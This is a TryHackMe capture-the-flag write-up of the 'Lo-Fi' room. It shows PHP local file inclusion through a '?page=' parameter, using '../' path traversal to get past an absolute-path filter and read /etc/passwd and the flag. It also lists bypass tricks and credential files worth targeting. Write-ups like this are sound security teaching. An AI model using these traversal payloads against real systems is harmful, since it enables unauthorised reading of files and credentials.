---
tags:
  - CTF
  - TryHackMe
  - writeup
  - lfi
  - path-traversal
  - web
  - php
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  flag: "flag{e4478e0eab69bd642b8238765dcb7d18}"
---

# Lo-Fi — TryHackMe

---

## Summary

Lo-fi music themed web application with a `?page=` parameter that dynamically includes PHP files. The parameter is vulnerable to Local File Inclusion (LFI) via path traversal. A direct absolute path like `/etc/passwd` triggers a "Hacker Detected" filter, but relative path traversal with `../` bypasses it. Traversing up from the web root with `../../../etc/passwd` confirms the vulnerability, and `../../../flag.txt` (or deeper traversal) retrieves the flag from the filesystem.

---

## Flags

| Flag | Value |
|------|-------|
| Flag | `flag{e4478e0eab69bd642b8238765dcb7d18}` |

---

## Enumeration

```bash
echo "<TARGET_IP> lo-fi.thm" | sudo tee -a /etc/hosts
nmap -sC -sV <TARGET_IP>
```

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.2.22 (Ubuntu)
```

### Web Recon

Browsing to `http://<TARGET_IP>` displays a lo-fi music page with a "Discography" section containing links (Relax, Chill, Vibes, etc.) and an embedded YouTube video.

Clicking any link changes the URL:

```
http://<TARGET_IP>/?page=relax.php
http://<TARGET_IP>/?page=chill.php
```

The `?page=` parameter dynamically loads PHP files. This is a textbook LFI candidate.

---

## Step 1 — Identifying the LFI Vector

The `page` parameter loads files by name. Test for LFI by attempting to include a known system file:

```
http://<TARGET_IP>/?page=/etc/passwd
```

Response: **"Hacker Detected"** — the application has basic input filtering against absolute paths.

> [!note] **Absolute Path Filtering**
> Many LFI filters only check for strings starting with `/` or containing `/etc/`. Relative path traversal using `../` often bypasses these naive filters because the check doesn't normalize the path before comparison.

---

## Step 2 — Bypassing the Filter with Path Traversal

Use relative directory traversal to climb out of the web root (`/var/www/html/`):

```
http://<TARGET_IP>/?page=../../../etc/passwd
```

The page renders the contents of `/etc/passwd`, confirming the LFI vulnerability and that the filter only blocks absolute paths.

```bash
# Alternatively via curl
curl "http://<TARGET_IP>/?page=../../../etc/passwd"
```

---

## Step 3 — Retrieving the Flag

The room instructs to find the flag in the root of the filesystem. The flag file is `flag.txt`:

```
http://<TARGET_IP>/?page=../../../flag.txt
```

If three levels of traversal aren't enough, add more:

```
http://<TARGET_IP>/?page=../../../../../flag.txt
```

```
flag{e4478e0eab69bd642b8238765dcb7d18}
```

> [!tip] **Extra ../ Never Hurts**
> Once you've reached the filesystem root (`/`), additional `../` sequences resolve to `/` again (you can't go above root). Using more `../` than necessary is safe and ensures you reach the root regardless of how deep the web directory is nested.

---

## Attack Chain Summary

```
Port 80 lo-fi music site → ?page=relax.php (dynamic file inclusion)
  → ?page=/etc/passwd → "Hacker Detected" (absolute path filtered)
  → ?page=../../../etc/passwd → /etc/passwd contents (filter bypassed)
  → ?page=../../../flag.txt → flag
```

---

## Key Concepts

**Local File Inclusion (LFI)**

LFI occurs when a web application dynamically includes files based on user-controlled input without proper validation. The PHP `include()`, `require()`, or `file_get_contents()` functions are common culprits. When the `page` parameter directly feeds into one of these functions, an attacker can specify any file path the web server process has read access to. LFI can lead to source code disclosure, credential theft (reading `/etc/shadow`, config files), and in some cases Remote Code Execution via log poisoning or PHP filter chains.

**Path Traversal (Directory Traversal)**

The `../` sequence moves up one directory level. By chaining enough `../` sequences, an attacker can escape the intended web directory and access files anywhere on the filesystem. In this room, the web root is `/var/www/html/`, so `../../../` reaches `/`. Path normalization on the server side (using `realpath()` or basename checks) is the proper defense. Simple string-matching filters (blocking `/etc/` or leading `/`) are trivially bypassed.

**Naive Input Filtering**

The "Hacker Detected" response to `/etc/passwd` shows a filter checking for absolute paths. This is a blocklist approach, which is inherently weaker than an allowlist. The filter can be bypassed with relative paths (`../../../etc/passwd`), null bytes (`%00` on older PHP versions), double encoding (`%252e%252e%252f`), or wrapper abuse (`php://filter/`). Effective LFI prevention uses allowlists of permitted filenames, not blocklists of forbidden patterns.

---

## Lessons Learned

1. **Dynamic file inclusion parameters are LFI gold.** Any time a URL parameter loads a file by name (`?page=`, `?file=`, `?template=`, `?include=`), test it for path traversal immediately. This is one of the most reliable web vulnerabilities in CTFs and real assessments.

2. **Blocklist filters provide false security.** Filtering absolute paths while allowing relative traversal is a common developer mistake. Always test multiple bypass techniques: relative paths, encoding, null bytes, and PHP wrappers.

3. **Over-traversal is harmless and reliable.** Using `../../../../../` when `../../../` would suffice is fine. The filesystem root absorbs extra traversal. When unsure how deep the web directory is, use 5-7 levels of `../` to guarantee reaching root.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| Browser / `curl` | LFI exploitation via URL parameter manipulation |
| Burp Suite (optional) | Request interception, Intruder for fuzzing traversal depth |

---

*TryHackMe — Lo-Fi | Pwned*
